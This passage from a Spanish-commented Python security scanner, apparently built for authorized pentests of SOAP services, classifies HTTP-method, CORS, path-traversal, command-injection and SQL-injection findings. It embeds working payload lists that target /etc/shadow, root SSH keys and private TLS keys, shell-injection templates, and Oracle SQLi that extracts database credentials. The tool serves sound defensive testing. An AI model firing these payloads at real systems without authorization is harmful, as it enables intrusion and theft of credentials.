            else:
                whys.append(f"El método {res.method} permite crear, modificar o eliminar "
                            f"recursos; un {code} sin Fault indica que está habilitado y "
                            f"podría permitir alteración no autorizada de datos o archivos.")
            fixes.append(f"Deshabilitar {res.method} si el servicio no lo requiere "
                         f"(para SOAP suele bastar POST); restringir los verbos permitidos "
                         f"en el servidor/WAF y exigir autenticación y autorización por método.")

    if res.method == "TRACE" and code == 200 and not is_fault:
        level = "high"
        notes.append("TRACE habilitado: posible Cross-Site Tracing (XST).")
        whys.append("TRACE refleja la petición completa; combinado con otras fallas "
                    "permite Cross-Site Tracing (XST) y exfiltrar cabeceras o cookies.")
        fixes.append("Deshabilitar TRACE en el servidor (p. ej. 'TraceEnable Off' en "
                     "Apache, o bloquear el verbo en IIS/Nginx).")

    if res.method == "OPTIONS" and code < 400:
        allow = res.resp_headers.get("Allow") or res.resp_headers.get("Access-Control-Allow-Methods")
        if allow:
            notes.append(f"OPTIONS anuncia métodos: {allow}")
            dangerous_adv = DANGEROUS_METHODS & {m.strip().upper() for m in allow.split(",")}
            if dangerous_adv:
                level = "medium" if level == "info" else level
                notes.append(f"Métodos peligrosos anunciados en Allow: {', '.join(sorted(dangerous_adv))}")
                whys.append(f"El servidor anuncia métodos peligrosos "
                            f"({', '.join(sorted(dangerous_adv))}) en la cabecera 'Allow', "
                            f"revelando superficie de ataque y verbos habilitados.")
                fixes.append("Restringir la cabecera 'Allow' a los métodos estrictamente "
                             "necesarios y deshabilitar los peligrosos.")

    if code == 405:
        allow = res.resp_headers.get("Allow")
        if not allow:
            level = "low" if level == "info" else level
            notes.append("405 sin cabecera 'Allow' (mala práctica: no indica métodos válidos).")

    if not accepted and level == "info":
        notes.append(f"Rechazado (status {code}).")

    return level, notes, " ".join(whys), " ".join(fixes)


def header_hygiene(res: Result) -> List[Tuple[str, str, str, str]]:
    """
    Revisa cabeceras de seguridad y de divulgación sobre una respuesta base.
    Cada hallazgo: (nivel, mensaje, justificación, remediación).
    """
    findings: List[Tuple[str, str, str, str]] = []
    h = res.resp_headers

    for sh in SECURITY_HEADERS:
        if sh not in h:
            findings.append(("low", f"Falta cabecera de seguridad: {sh}", "", ""))

    for dh in DISCLOSURE_HEADERS:
        if dh in h:
            findings.append((
                "medium",
                f"Divulgación de tecnología en '{dh}': {h[dh]}",
                f"La cabecera '{dh}: {h[dh]}' revela el producto o versión del servidor, "
                f"facilitando al atacante buscar vulnerabilidades conocidas de ese componente.",
                f"Ocultar o normalizar la cabecera (p. ej. 'ServerTokens Prod' y "
                f"'ServerSignature Off' en Apache, remover 'X-Powered-By', etc.).",
            ))

    # CORS permisivo
    if h.get("Access-Control-Allow-Origin") == "*":
        findings.append((
            "medium",
            "CORS abierto: Access-Control-Allow-Origin: *",
            "Un origen comodín '*' permite que cualquier sitio lea las respuestas del "
            "servicio, con riesgo de fuga de datos si la respuesta contiene información sensible.",
            "Restringir CORS a una lista blanca de orígenes confiables; nunca usar '*' "
            "en servicios con datos sensibles.",
        ))
    if h.get("Access-Control-Allow-Credentials", "").lower() == "true" and \
       h.get("Access-Control-Allow-Origin") == "*":
        findings.append((
            "high",
            "CORS inseguro: credenciales permitidas con origen '*'.",
            "Permitir credenciales (cookies/autenticación) junto con un origen '*' expone "
            "las sesiones de los usuarios a cualquier sitio web.",
            "No combinar 'Access-Control-Allow-Credentials: true' con origen '*'; "
            "especificar orígenes concretos y confiables.",
        ))

    return findings


# --------------------------------------------------------------------------- #
#  Payloads de path traversal
# --------------------------------------------------------------------------- #
# Lista por defecto, usada si no se indica --traversal-file.
DEFAULT_TRAVERSAL_PAYLOADS = [
    "/etc/passwd",
    "/etc/hostname",
    "/etc/machine-id",
    "/etc/nonexistentfile123",
    "../../etc/passwd",
    "../../etc/shadow",
    "../../root/.ssh/id_rsa",
    "../../proc/self/environ",
    "../../../../etc/passwd",
    "../../../../etc/shadow",
    "../../../../root/.ssh/id_rsa",
    "../../../../proc/self/environ",
    "../../../../../../etc/passwd",
    "../../../../../../etc/shadow",
    "../../../../../../root/.ssh/id_rsa",
    "../../../../../../proc/self/environ",
    "../../../../../../../../etc/passwd",
    "../../../../../../../../etc/shadow",
    "../../../../../../../../root/.ssh/id_rsa",
    "../../../../../../../../proc/self/environ",
    "../../../../../../../../../etc/passwd",
    "../../../../../../../../../etc/shadow",
    "../../../../etc/ssl/private/server.key",
    "../../../../etc/pki/tls/private/localhost.key",
    "../../../../etc/ipsec.secrets",
    "../../../../etc/sudoers../",
    "../opt/datapower/config/auto-startup.cfg",
    "../../../../opt/datapower/config/auto-startup.cfg",
    "../../../../../../../../opt/datapower/config/auto-startup.cfg",
    "../../../../opt/ibm/datapower/etc/management.cfg",
    "../../../../opt/datapower/logstore/default/default.log",
    "../../../../opt/datapower/certstore/",
    "../../../../usr/local/dpbroker/etc/webgui/",
    "../../../../srv/soap/wsdl/service.wsdl",
    "../../opt/datapower/config/auto-startup.cfg",
    "..%2fetc%2fpasswd",
    "..%2f..%2fetc%2fpasswd",
    "..%2f..%2f..%2fetc%2fpasswd",
    "..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "..%2f..%2f..%2f..%2f..%2f..%2f..%2fetc%2fpasswd",
    "%2e%2e%2f%2e%2e%2fetc%2fpasswd",
    "..%2f..%2froot%2f.ssh%2fid_rsa",
    "..%2f..%2f..%2f..%2f..%2froot%2f.ssh%2fid_rsa",
    "..%2f..%2f..%2f..%2f..%2fetc%2fshadow",
    "..%2f..%2f..%2f..%2f..%2fproc%2fself%2fenviron",
]

# Lista por defecto de métodos, usada si no se indica --methods-file ni --methods.
DEFAULT_METHODS = ["GET", "POST", "PUT", "DELETE", "PATCH",
                   "OPTIONS", "HEAD", "TRACE", "CONNECT"]


def load_lines(path: str, upper: bool = False) -> List[str]:
    """
    Lee un .txt y devuelve una entrada por línea.
    Ignora líneas vacías y comentarios que empiezan por '#'.
    """
    try:
        with open(path, "r", encoding="utf-8") as f:
            raw = f.readlines()
    except OSError as e:
        sys.exit(f"[!] No se pudo leer el archivo '{path}': {e}")

    out: List[str] = []
    for ln in raw:
        s = ln.strip()
        if not s or s.startswith("#"):
            continue
        out.append(s.upper() if upper else s)
    if not out:
        sys.exit(f"[!] El archivo '{path}' no contenía entradas utilizables.")
    return out


def build_traversal_urls(base_url: str,
                         payloads: List[str]) -> List[Tuple[str, str]]:
    """
    Devuelve lista de (payload, url) anexando el traversal al final del path.
    Conserva la URL ORIGINAL COMPLETA (incluido el nombre del WS) y el query
    string; el payload se añade después, separado por una sola barra.

    Ej.: base '/IntegrationBus/soap/ORQProductos0040' + payload
         '/icons/../../../../etc/passwd'  =>
         '/IntegrationBus/soap/ORQProductos0040/icons/../../../../etc/passwd'
    """
    parsed = urllib.parse.urlsplit(base_url)
    base_path = parsed.path if parsed.path else "/"
    base_path = base_path.rstrip("/")   # sin barra final para unir con una sola

    urls = []
    for p in payloads:
        # lstrip('/') evita barras dobles cuando el payload ya empieza con '/'.
        new_path = f"{base_path}/{p.lstrip('/')}"
        new = urllib.parse.urlunsplit(
            (parsed.scheme, parsed.netloc, new_path, parsed.query, "")
        )
        urls.append((p, new))
    return urls


def _ct(res: Result) -> str:
    return (res.resp_headers.get("Content-Type") or "").split(";")[0].strip().lower()


def _cd(res: Result) -> str:
    return (res.resp_headers.get("Content-Disposition") or "").strip().lower()


def _similar_response(a: Result, b: Result, check_cd: bool = True) -> bool:
    """
    ¿Dos respuestas son esencialmente la misma? (mismo status, mismo
    Content-Type, tamaño parecido y —opcional— mismo Content-Disposition).
    Se usa para descartar falsos positivos comparando contra baselines.
    """
    if not a.status or not b.status:
        return False
    if a.status != b.status:
        return False
    if _ct(a) != _ct(b):
        return False
    if a.length and b.length:
        ratio = b.length / max(a.length, 1)
        if ratio > 1.15 or ratio < 0.85:
            return False
    if check_cd and _cd(a) != _cd(b):
        return False
    return True


def classify_traversal(baseline: Result, res: Result,
                       control: Optional[Result] = None) -> Tuple[str, List[str], str, str]:
    """
    Clasifica una respuesta de traversal comparándola contra DOS referencias:
      - baseline: la petición original válida (respuesta "normal" del servicio).
      - control : una petición con una ruta inexistente (cómo responde el
                  servidor a un path que no resuelve a ningún archivo).
    Si la respuesta al payload es equivalente a cualquiera de las dos, NO es
    hallazgo (el servidor ignoró la ruta o la trató como un path inválido más).
    Solo analiza status + cabeceras (no el body).
    """
    notes: List[str] = []
    whys: List[str] = []
    fixes: List[str] = []
    if res.error:
        return "error", [res.error], "", ""

    code = res.status or 0
    level = "info"

    FIX_TRAVERSAL = ("Validar y canonicalizar las rutas en el servidor; rechazar "
                     "secuencias '../', '..\\', '%2e%2e' y codificaciones dobles; "
                     "no construir rutas de archivo a partir de entrada del usuario y "
                     "usar listas blancas de recursos con controles de acceso.")

    # ---- Ratificación con baselines: descartar falsos positivos ----
    # Igual a la baseline válida => el servicio ignoró la ruta y respondió lo normal.
    if _similar_response(baseline, res, check_cd=True):
        return "info", [f"Respuesta equivalente a la baseline (status {code}); la ruta "
                        f"fue ignorada, sin indicio de traversal."], "", ""
    # Igual al control de ruta inexistente => manejo genérico de rutas inválidas.
    if control and not control.error and _similar_response(control, res, check_cd=False):
        return "info", [f"Respuesta equivalente al control de ruta inexistente "
                        f"(status {code}); sin indicio de traversal."], "", ""
    # Lectura de archivo CONFIRMADA: el body trae la firma de un archivo del
    # sistema (passwd, web.xml, clave privada, etc.) => ALTO sin ambigüedad.
    leak = _file_leak_evidence(res.body_text)
    if leak and code < 400:
        notes.append(f"Lectura de archivo CONFIRMADA: la respuesta contiene {leak}.")
        whys.append(f"La respuesta al payload de traversal contiene el contenido de un "
                    f"archivo del sistema ({leak}), lo que confirma Path Traversal / LFI: "
                    f"el servidor sirvió un archivo fuera del directorio previsto.")
        return "high", notes, " ".join(whys), FIX_TRAVERSAL

    # Si la respuesta sigue siendo un sobre SOAP, NO hay lectura de archivo: el
    # bus/ESB normalizó los '../' y enrutó a otra operación (o devolvió un Fault).
    # Un LFI real devolvería el contenido CRUDO del archivo, no un SOAP.
    if _looks_like_soap(res.body_text):
        return "info", [f"Respuesta SOAP (status {code}); el gateway procesó la ruta como "
                        f"otra operación/Fault, no hubo lectura de archivo."], "", ""

    # Guarda explícita: una respuesta 4xx/5xx = la ruta fue RECHAZADA (p. ej. 404
    # Not Found / SOAP Fault "No static resource"). No hubo lectura de archivo, así
    # que NUNCA es un hallazgo de traversal por sí misma.
    if code >= 400:
        return "info", [f"La ruta manipulada fue rechazada (status {code}); sin lectura "
                        f"de archivo, no es indicio de traversal."], "", ""

    ct_base, ct_now = _ct(baseline), _ct(res)
    cd_base, cd_now = _cd(baseline), _cd(res)

    # Señal 1: cambio de código hacia 2xx donde la baseline/control daban error.
    base_err = (baseline.status or 0) >= 400
    ctrl_err = bool(control) and (control.status or 0) >= 400
    if (base_err or ctrl_err) and code < 400:
        # Un cambio de status 4xx->2xx NO confirma lectura de archivo: en un
        # ESB/gateway (IIB) basta con que éste normalice los '../' y enrute la
        # petición a una operación válida para obtener un 2xx. Sin firma de
        # contenido de archivo (ya verificada arriba), es solo SOSPECHA => MEDIO,
        # requiere verificación manual. ALTO queda reservado a lectura confirmada.
        level = "medium" if level == "info" else level
        ref = baseline.status if base_err else (control.status if control else None)
        notes.append(f"Status cambió {ref} -> {code} con payload traversal "
                     f"(sospecha, requiere verificación manual).")
        whys.append(f"El payload de recorrido de rutas devolvió {code} donde una ruta "
                    f"normal/inexistente daba {ref}. OJO: esto por sí solo NO confirma "
                    f"traversal; un gateway/ESB que normaliza los '../' y reenruta a otra "
                    f"operación también produce este cambio. Revisar manualmente la "
                    f"respuesta para descartar falso positivo; solo se confirma LFI si el "
                    f"cuerpo trae contenido de un archivo del sistema.")
        fixes.append(FIX_TRAVERSAL)

    # Señal 2: cambio notable de Content-Length respecto a la baseline.
    if code < 400 and baseline.length and res.length:
        ratio = res.length / max(baseline.length, 1)
        if ratio > 1.5 or ratio < 0.5:
            level = "medium" if level == "info" else level
            notes.append(f"Content-Length difiere de baseline "
                         f"({baseline.length} -> {res.length}).")
            whys.append(f"El tamaño de la respuesta difiere notablemente de la baseline "
                        f"({baseline.length} -> {res.length} bytes), posible señal de que "
                        f"se devolvió un recurso distinto al esperado.")
            fixes.append(FIX_TRAVERSAL)

    # Señal 3: Content-Type distinto al de la baseline, SOLO en respuestas < 400.
    # (Un 4xx/5xx = la ruta fue rechazada; su página de error tiene otro
    #  content-type (json/html) y NO es indicio de traversal.)
    if code < 400 and ct_base and ct_now and ct_base != ct_now:
        level = "medium" if level == "info" else level
        notes.append(f"Content-Type cambió: {ct_base} -> {ct_now}")
        whys.append(f"El tipo de contenido cambió respecto a la baseline "
                    f"({ct_base} -> {ct_now}), indicio de que el servidor sirvió otro tipo "
                    f"de recurso ante la ruta manipulada.")
        fixes.append(FIX_TRAVERSAL)

    # Señal 4: Content-Disposition NUEVO o DISTINTO respecto a la baseline.
    # (Si la baseline ya trae el mismo header, es un header por defecto del
    #  gateway y NO se considera hallazgo.)
    if cd_now and code < 400 and cd_now != cd_base:
        is_attachment = cd_now.startswith("attachment")
        if is_attachment:
            level = "high"
        else:
            level = "medium" if level == "info" else level
        notes.append(f"Content-Disposition nuevo/distinto vs baseline: "
                     f"'{res.resp_headers.get('Content-Disposition')}'")
        whys.append(f"La respuesta al payload trae un 'Content-Disposition' que la baseline "
                    f"no tenía (o distinto){' de tipo attachment' if is_attachment else ''}, "
                    f"lo que sugiere que el servidor ofrece un archivo distinto al habitual "
                    f"ante la ruta manipulada.")
        fixes.append(FIX_TRAVERSAL)

    if level == "info":
        notes.append(f"Sin anomalía evidente (status {code}).")
    # La remediación es la misma para todas las señales de traversal: una sola vez.
    fix_out = FIX_TRAVERSAL if fixes else ""
    return level, notes, " ".join(whys), fix_out


# --------------------------------------------------------------------------- #
#  Confirmación de inyección de comandos (PoC no destructivo)
# --------------------------------------------------------------------------- #
# SOLO comandos de LECTURA e inofensivos, para DEMOSTRAR explotabilidad en un
# pentest autorizado. No se admite ejecución de comandos arbitrarios a propósito.
# Cada comando trae las expresiones regulares que confirman su salida en la
# respuesta (es la única parte del script que inspecciona el body). TODAS las
# inyecciones de comandos se validan por la FORMA de su salida: cada regex debe
# ser por sí sola evidencia fuerte (classify_cmdi confirma con que CUALQUIERA
# matchee), para no producir falsos positivos. La búsqueda es sensible a
# mayúsculas y sin multilínea, por eso los inicios de línea usan '\n' explícito.
CMDI_COMMANDS: Dict[str, List[str]] = {
    # id: identidad y uid/gid del proceso.
    "id": [r"uid=\d+\([^)]+\)", r"gid=\d+\("],
    # ip a: interfaces de red (direcciones y capa de enlace).
    "ip a": [r"\binet\s+\d{1,3}(\.\d{1,3}){3}", r"link/(ether|loopback)",
             r"\d+:\s+\w+:\s+<[A-Z,]+>"],
    # uname -a: kernel, host y arquitectura.
    "uname -a": [r"Linux\s+\S+\s+\d+\.\d+\.\d+", r"#\d+[ -].*SMP",
                 r"\b(x86_64|aarch64|GNU/Linux)\b"],
    # hostname: nombre de host (solo confirma si difiere del host del servicio;
    # por sí solo un token no es fiable, así que NO se incluye un regex genérico).
    # cat /etc/passwd: cuentas del sistema (mismas firmas que la fuga de archivo).
    "cat /etc/passwd": [r"root:.*:0:0:", r"daemon:.*:/usr/sbin",
                        r"(nobody|bin|sys|sync):[^:]*:\d+:\d+:"],
    # cat /etc/shadow: hashes de contraseña (confirma lectura privilegiada).
    "cat /etc/shadow": [r"root:[*!]?\$[0-9a-z]{1,3}\$",
                        r":\$(1|5|6|y|2[aby]?)\$[./A-Za-z0-9]{8,}:"],
    # uptime: tiempo de actividad y carga del sistema.
    "uptime": [r"load average[s]?:\s*\d", r"\d{1,2}:\d{2}(:\d{2})?\s+up\s+"],
    # ps -ef: procesos en ejecución (cabecera y líneas de proceso de root).
    "ps -ef": [r"\bPID\b\s+\bPPID\b", r"\broot\s+\d+\s+\d+\s+\d+\s"],
    # netstat -an: puertos/conexiones de red.
    "netstat -an": [r"\btcp\d?\s+\d+\s+\d+\s+\d", r"\b(LISTEN|ESTABLISHED)\b\s*$",
                    r":\d+\s+\d{1,3}(\.\d{1,3}){3}:"],
    # env: variables de entorno (posible exposición de secretos).
    "env": [r"(^|\n)PATH=/", r"(^|\n)(HOME|PWD|SHELL|HOSTNAME)=/?\S"],
    # ls -la /: listado del directorio raíz (permisos + conteo de enlaces).
    "ls -la /": [r"(^|\n)total\s+\d+", r"[dlbcps-][rwxsStT-]{9}[ .+]\s*\d+\s"],
}

# Plantillas típicas de inyección de comandos en SO. {CMD} se sustituye.
CMDI_TEMPLATES = [
    ";{CMD}",
    "|{CMD}",
    "||{CMD}",
    "&&{CMD}",
    "&{CMD}",
    "`{CMD}`",
    "$({CMD})",
    "\n{CMD}",
    "%0a{CMD}",
    "; {CMD} #",
]


def _inject_value(value: str, payload: str) -> str:
    """Devuelve el valor original con el payload de inyección anexado."""
    return f"{value}{payload}"


def build_cmdi_injections(req: ParsedRequest,
                          commands: List[str]) -> List[dict]:
    """
    Construye los casos de inyección de comandos a partir de la petición.
    Inyecta en: cada parámetro del query string, y cada campo del body
    (urlencoded 'k=v&...') o, para body XML/raw, en el valor de cada elemento
    <tag>valor</tag>. Conserva método y body salvo la parte inyectada.
    Devuelve dicts: {desc, method, url, body, cmd, template}.
    """
    cases: List[dict] = []
    parsed = urllib.parse.urlsplit(req.url)
    body_text = req.body.decode("utf-8", "replace") if req.body else ""

    for cmd in commands:
        for tpl in CMDI_TEMPLATES:
            payload = tpl.replace("{CMD}", cmd)

            # 0) Inyección en el PATH de la URL (p. ej. /ws/op;id, /ws/op%0aid).
            #    Se omiten plantillas con salto de línea crudo, inválido en un path.
            if "\n" not in tpl:
                new_path = parsed.path + payload
                new_url = urllib.parse.urlunsplit(
                    (parsed.scheme, parsed.netloc, new_path, parsed.query, ""))
                cases.append({"desc": f"path {tpl}", "method": req.method,
                              "url": new_url, "body": req.body,
                              "cmd": cmd, "template": tpl})

            # 1) Inyección en parámetros del query string
            if parsed.query:
                pairs = urllib.parse.parse_qsl(parsed.query, keep_blank_values=True)
                for i in range(len(pairs)):
                    newp = list(pairs)
                    k, v = newp[i]
                    newp[i] = (k, _inject_value(v, payload))
                    new_q = urllib.parse.urlencode(newp)
                    new_url = urllib.parse.urlunsplit(
                        (parsed.scheme, parsed.netloc, parsed.path, new_q, ""))
                    cases.append({"desc": f"query[{k}] {tpl}", "method": req.method,
                                  "url": new_url, "body": req.body,
                                  "cmd": cmd, "template": tpl})

            # 2) Inyección en campos de un body urlencoded
            if body_text and "=" in body_text and "<" not in body_text:
                bpairs = urllib.parse.parse_qsl(body_text, keep_blank_values=True)
                for i in range(len(bpairs)):
                    newb = list(bpairs)
                    k, v = newb[i]
                    newb[i] = (k, _inject_value(v, payload))
                    new_body = urllib.parse.urlencode(newb).encode("utf-8")
                    cases.append({"desc": f"body[{k}] {tpl}", "method": req.method,
                                  "url": req.url, "body": new_body,
                                  "cmd": cmd, "template": tpl})

            # 3) Inyección en valores de elementos XML/SOAP <tag>valor</tag>
            if body_text and "<" in body_text:
                def _inj_xml(m):
                    return f"{m.group(1)}{_inject_value(m.group(2), payload)}{m.group(3)}"
                # Inyecta en el PRIMER elemento con texto no vacío (evita explosión de casos)
                new_body_text, n = re.subn(
                    r"(<([A-Za-z_][\w:.-]*)>)([^<>]+)(</\2>)",
                    lambda m: f"{m.group(1)}{_inject_value(m.group(3), payload)}{m.group(4)}",
                    body_text, count=1)
                if n:
                    cases.append({"desc": f"xml-body {tpl}", "method": req.method,
                                  "url": req.url, "body": new_body_text.encode("utf-8"),
                                  "cmd": cmd, "template": tpl})

    return cases


def _extract_evidence(body_text: str, cmd: str, maxlen: int = 160) -> str:
    """Devuelve el primer fragmento del body que coincide con la salida del comando."""
    for rx in CMDI_COMMANDS.get(cmd, []):
        m = re.search(rx, body_text)
        if m:
            start = max(0, m.start() - 10)
            frag = body_text[start:m.end() + 40].replace("\n", " ").strip()
            return (frag[:maxlen] + "…") if len(frag) > maxlen else frag
    return ""


def classify_cmdi(res: Result, body_text: str, cmd: str) -> Tuple[str, List[str], str, str]:
    """
    Confirma ejecución de comandos buscando la salida de 'cmd' en el body.
    Si aparece => ALTO (RCE confirmada). Es la única parte que lee el body.
    """
    if res.error:
        return "error", [res.error], "", ""

    for rx in CMDI_COMMANDS.get(cmd, []):
        if re.search(rx, body_text):
            notes = [f"RCE CONFIRMADA: la salida de '{cmd}' aparece en la respuesta."]
            why = (f"EXPLOTABILIDAD DEMOSTRADA: la respuesta contiene la salida del comando "
                   f"'{cmd}' inyectado, lo que prueba ejecución de comandos del sistema "
                   f"operativo (OS Command Injection / RCE). Un atacante podría ejecutar "
                   f"comandos arbitrarios en el servidor con los privilegios del servicio; "
                   f"por tratarse de explotación confirmada se clasifica como CRÍTICA.")
            fix = ("No pasar entrada del usuario a intérpretes de comandos del sistema; usar "
                   "APIs nativas en lugar de shell; si es inevitable, validar con listas "
                   "blancas estrictas y escapar/parametrizar; ejecutar el servicio con el "
                   "mínimo privilegio y aislarlo (p. ej. contenedor sin shell).")
            return "critical", notes, why, fix

    return "info", [f"Sin evidencia de ejecución de '{cmd}'."], "", ""


# --------------------------------------------------------------------------- #
#  Inyección en valores de etiquetas XML: SQLi y validación de tipo
# --------------------------------------------------------------------------- #
# Payloads SQLi por defecto (uno por "prueba"; se auto-deriva la contraparte
# falsa para la comparación booleana). Se pueden ampliar con --sqli-file.
DEFAULT_SQLI_PAYLOADS = [
    "'",
    "''",
    "' OR '1'='1",
    "\" OR \"1\"=\"1",
    "') OR ('1'='1",
    "admin'--",
    "' OR 1=1--",
    "' AND 1=1--",
    "' AND 'a'='a",
    "' ORDER BY 1--",
    "' ORDER BY 2--",
    "' ORDER BY 3--",
    "' ORDER BY 4--",
    "' ORDER BY 5--",
    "' ORDER BY 6--",
    "' ORDER BY 7--",
    "' ORDER BY 8--",
    "' UNION SELECT NULL--",
    "' UNION SELECT NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL--",
    "' UNION SELECT NULL,NULL,NULL,NULL,NULL--",
    "' AND 1=1 UNION SELECT NULL,NULL,NULL FROM dual--",
    "' OR 1=1 UNION SELECT NULL,NULL,NULL FROM dual--",
    "' AND DBMS_PIPE.RECEIVE_MESSAGE('a',5)='a'--",
    " ' or '1'='1",
    "' AND 1=utl_inaddr.get_host_address((SELECT banner FROM v$version WHERE ROWNUM=1)) AND 'i'='i",
    "' AND 1=utl_inaddr.get_host_address((SELECT SYS.LOGIN_USER FROM DUAL)) AND 'i'='i",
    "' AND 1=utl_inaddr.get_host_address((SELECT SYS.DATABASE_NAME FROM DUAL)) AND 'i'='i",
    "' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT SYS_CONTEXT('USERENV','CURRENT_USER') FROM DUAL))-- -",
    "' AND 1=UTL_INADDR.GET_HOST_NAME((SELECT USER FROM DUAL))-- -",
    "' UNION SELECT NULL,(SELECT banner FROM v$version WHERE ROWNUM=1),NULL FROM dual--",
    "' UNION SELECT NULL,(SELECT instance_name FROM v$instance),NULL FROM dual--",
    "' UNION SELECT NULL,(SELECT SYS_CONTEXT('USERENV','CURRENT_SCHEMA')||':'||USER FROM dual),NULL FROM dual--",
    "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT banner FROM v$version WHERE ROWNUM=1))--",
    "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT USER||'@'||SYS_CONTEXT('USERENV','CURRENT_SCHEMA') FROM dual))--",
    "' UNION SELECT NULL,(SELECT owner FROM all_users WHERE ROWNUM=1),NULL FROM dual--",
    "' UNION SELECT NULL,(SELECT owner||'.'||table_name FROM all_tables WHERE ROWNUM=1),NULL FROM dual--",
    "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT owner||'.'||table_name FROM all_tables WHERE ROWNUM=1))--",
    "' UNION SELECT NULL,(SELECT column_name FROM all_tab_columns WHERE table_name='USERS' AND ROWNUM=1),NULL FROM dual--",
    "' UNION SELECT NULL,(SELECT username||':'||password FROM users WHERE ROWNUM=1),NULL FROM dual--",
    "' AND 1=CTXSYS.DRITHSX.SN(1,(SELECT username||':'||password FROM users WHERE ROWNUM=1))--",
    "' AND (SELECT CASE WHEN (SELECT COUNT(*) FROM all_users)>0 THEN DBMS_PIPE.RECEIVE_MESSAGE('a',5) ELSE 'x' END FROM dual)='a--",
]

# Payloads de caracteres especiales / validación de tipo (números, letras,
# símbolos y STRINGS GIGANTES para probar límites y overflow, p. ej. el error
# CWF/WMB-5168 de IIB). Se usan en campos del body; se pueden cambiar con
# --type-file. 20 payloads por defecto.
DEFAULT_TYPE_PAYLOADS = [
    # Números atípicos / límites
    "-1",
    "0",
    "1.5",
    "007",
    "999999999999999999999",
    "0x1F",
    # Letras
    "ABCDEF",
    "abcXYZ",
    # Símbolos / caracteres especiales
    "!@#$%^&*()_+",
    "<>\"'&;",
    "';--",
    "${7*7}",
    "`id`",
    "%00",
    # Mezclas
    "123ABC!@#",
    "\t\n\r ",
    # Strings gigantes (prueba de límites/overflow: longitud de campo, CWF/WMB)
    "A" * 256,
    "A" * 1024,
    "9" * 2048,
    "(" * 512 + "1234567890ABCDEFGHIJKLMNOPQRSTUVWXYZ",
]

# Firmas de error de motores SQL (evidencia de SQLi basada en error).
SQLI_ERROR_SIGNATURES = [
    r"SQL syntax", r"mysql_fetch", r"valid MySQL result", r"MySqlException",
    # Oracle: SOLO códigos de ERROR DE SINTAXIS SQL (indican que el payload rompió
    # la gramática de la consulta => inyección). Los códigos de datos/restricción
    # (ORA-00001 unique, ORA-01400 not null, ORA-02291 FK, etc.) NO son sintaxis:
    # se tratan como divulgación de error interno (ver INTERNAL_ERROR_SIGNATURES).
    r"ORA-00900", r"ORA-00904", r"ORA-00907", r"ORA-00911", r"ORA-00917",
    r"ORA-00920", r"ORA-00923", r"ORA-00933", r"ORA-00936", r"ORA-01756",
    r"ORA-01789", r"ORA-01722",
    r"Oracle.*Driver", r"quoted string not properly terminated",
    r"PostgreSQL.*ERROR", r"org\.postgresql", r"syntax error at or near",
    r"Microsoft OLE DB", r"ODBC .*Driver", r"Incorrect syntax near",
    r"Unclosed quotation mark", r"com\.microsoft\.sqlserver",
    r"java\.sql\.SQLException", r"SQLSTATE", r"SQLiteException",
    r"System\.Data\.SqlClient", r"Warning.*\Wmysqli?_",
]

# Firmas de divulgación de ERRORES INTERNOS (middleware, broker, trazas de pila).
# No incluye errores de validación de esquema (XSD), que son esperados.
# Cada par es (regex, descripción corta de qué revela).
INTERNAL_ERROR_SIGNATURES = [
    (r"WMB-\d+", "IBM Integration Bus / WebSphere Message Broker (WMB-####)"),
    (r"\bBIP\d{3,5}\b", "IBM IIB/ACE (mensaje BIP####)"),
    (r"CWFWorker|CWF Data Overflow|Custom Wire Format", "parser CWF de IIB (overflow/longitud)"),
    (r"\bCICS\b", "backend CICS (mainframe)"),
    (r"DFDL|MRM parser", "parser DFDL/MRM de IIB"),
    (r"Exception in thread", "traza de excepción Java"),
    (r"\bat [\w.$]+\([\w.$ ]+\.java:\d+\)", "traza de pila Java (archivo:línea)"),
    (r"java\.lang\.[A-Za-z]+Exception", "excepción java.lang.*"),
    (r"javax?\.[\w.]+Exception", "excepción javax/javax.*"),
    (r"com\.ibm\.[\w.]+", "clase interna com.ibm.*"),
    (r"org\.springframework\.", "framework Spring (org.springframework.*)"),
    (r"nested exception is", "excepción anidada (Spring/Java)"),
    (r"Traceback \(most recent call last\)", "traza de Python"),
    (r"System\.[A-Za-z.]+Exception", "excepción .NET (System.*)"),
    (r"WebSphere|WAS\d", "IBM WebSphere Application Server"),
    (r"weblogic\.", "Oracle WebLogic (weblogic.*)"),
    (r"\bstack ?trace\b", "stack trace expuesto"),
    # Errores de base de datos que NO son de sintaxis (constraint/datos): no
    # confirman inyección, pero sí divulgan el motor y el esquema => BAJO.
    (r"ORA-\d{5}", "error de base de datos Oracle divulgado (ORA-#####)"),
    (r"could not execute (?:statement|batch)",
     "error de persistencia JPA/Hibernate divulgado"),
    (r"org\.hibernate\.", "framework Hibernate (org.hibernate.*) divulgado"),
    (r"ConstraintViolationException|DataIntegrityViolation",
     "violación de restricción de BD divulgada"),
]


# --------------------------------------------------------------------------- #
#  Catálogo de estándares (mapea cada hallazgo -> entrada del diccionario Burp)
# --------------------------------------------------------------------------- #
# Nombre y estándar(es) por tipo de hallazgo, alineados con el vulns.json del
# plugin. Se puede sobreescribir en runtime con --catalog <vulns.json> para que
# las columnas "Nombre" y "estandar" del CSV reflejen EXACTAMENTE el diccionario
# (incluso editado) del plugin.
DEFAULT_CATALOG: Dict[str, Tuple[str, str]] = {
    "command-injection": ("Inyección de comandos del sistema operativo", "STD-CSA-INY-5.3.2.1"),
    "xxe": ("Entidad externa XML (XXE)", "STD-CSA-INY-5.3.2.1"),
    "xslt-injection": ("Inyección XSLT", "STD-CSA-INY-5.3.2.1"),
    "ws-security-bypass": ("Verificación insuficiente de WS-Security",
                           "STD-CSA-CDA-5.1.2.7, STD-CSA-CDA-5.1.2.9, STD-CSA-CDA-5.1.2.10"),
    "sqli": ("Inyección SQL", "STD-CSA-INY-5.3.2.3"),
    "sqli-blind": ("Inyección SQL a ciegas", "STD-CSA-INY-5.3.2.3, STD-CSA-INY-5.3.2.4"),
    "path-traversal": ("Salto de directorio (Path Traversal)", "STD-CSA-CDA-5.1.2.4"),
    "security-headers-missing": ("Cabeceras de seguridad ausentes", "STD-CSA-MCS-5.4.2.1"),
    "clickjacking": ("Clickjacking", "STD-CSA-MCS-5.4.2.2"),
